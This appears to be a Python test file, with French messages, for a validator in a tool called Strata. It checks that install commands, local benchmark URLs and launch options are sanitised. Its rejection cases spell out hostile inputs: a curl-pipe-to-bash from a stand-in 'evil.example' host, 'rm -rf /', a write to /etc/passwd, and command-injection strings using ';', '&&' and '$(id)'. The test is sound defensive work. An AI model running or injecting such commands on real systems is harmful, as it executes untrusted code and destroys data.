#!/usr/bin/env python3
"""Strata, phase 0 : commande d'installation, mesure et scripts des tâches."""
import os, subprocess, sys
sys.dont_write_bytecode = True
LIB = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src", "rootfs", "usr", "local", "lib", "ollamabuntu")
sys.path.insert(0, LIB)
import strata as S
n = 0
def ok(c, m):
    global n; n += 1; print(("[%02d] OK   - " if c else "[%02d] ÉCHEC - ") % n + m, flush=True)
    if not c: sys.exit(1)
def refuses(f, *a):
    try: f(*a); return False
    except ValueError: return True
good = "curl -fsSL https://github.com/Niko1221/Strata/releases/latest/download/install.sh | bash"
c = S.install_clean(good)
ok(c.startswith("curl -fsSL 'https://github.com/Niko1221/Strata/") and c.endswith("| bash"), "commande du dépôt acceptée, adresse mise entre guillemets")
ok(S.install_clean("") == "", "commande vide : non renseignée")
ok(S.install_clean("wget -qO- https://raw.githubusercontent.com/Niko1221/Strata/main/install.sh | sudo sh") != "", "wget et sudo sh acceptés")
for bad in ("curl https://evil.example/x.sh | bash", "curl https://github.com/other/Strata/x.sh | bash", good + "; rm -rf /", good + " && id", good + " > /etc/passwd",
            "curl 'https://github.com/Niko1221/Strata/$(id)' | bash", "curl https://github.com/Niko1221/Strata/x.sh | bash -c 'id'", "rm -rf /", "bash -c 'curl x'"):
    ok(refuses(S.install_clean, bad), "refusée : " + bad[:60])
ok(S.bench_clean("http://127.0.0.1:8080/", "qwen4", 3) == ("http://127.0.0.1:8080", "qwen4", 3), "mesure : adresse locale et modèle acceptés")
ok(S.bench_clean("http://localhost:11700", "a", 99)[2] == 6 and S.bench_clean("http://localhost:11700", "a", 1)[2] == 2, "nombre d'essais borné (2 à 6)")
for url, model in (("http://10.0.0.5:8080", "m"), ("https://127.0.0.1:8080", "m"), ("http://127.0.0.1:8080/x", "m"), ("http://127.0.0.1:8080", "m'; id"), ("http://127.0.0.1:8080", "")):
    ok(refuses(S.bench_clean, url, model), "mesure refusée : %s %r" % (url, model))
for kind in ("check", "bench", "install", "plan", "launch", "status", "stop"):
    sc = S.script(kind, good, "http://127.0.0.1:8080", "qwen4")
    ok(subprocess.run(["bash", "-n"], input=sc.encode()).returncode == 0, "script « %s » : syntaxe shell valide" % kind)
ins = S.script("install", good)
ok("export HOME=/var/lib/ollamabuntu/strata/home" in ins and ins.index("export HOME") < ins.index("curl"), "installation : dossier personnel de Strata défini avant la commande (la tâche n'a pas de HOME)")
ok(S.args_clean("  --family qwen  --model Qwen3.6-35B-A3B ") == "--family qwen --model Qwen3.6-35B-A3B", "options de lancement normalisées")
for bad in ("--model x; id", "--model $(id)", "--stop", "--model x | sh", "a" * 201):
    ok(refuses(S.args_clean, bad), "options refusées : " + bad[:30])
ok("strata launch --no-tui --family qwen" in S.script("launch", "", "", "", 3, "--family qwen") and "launch --stop" in S.script("stop"), "scripts de lancement et d'arrêt")
ok(refuses(S.script, "install", "", "", ""), "installation sans commande refusée")
ok(refuses(S.script, "inconnue"), "tâche inconnue refusée")
ok(subprocess.run(["bash", "-n", os.path.join(LIB, "strata-phase0.sh")]).returncode == 0, "strata-phase0.sh : syntaxe valide")
print("OK")
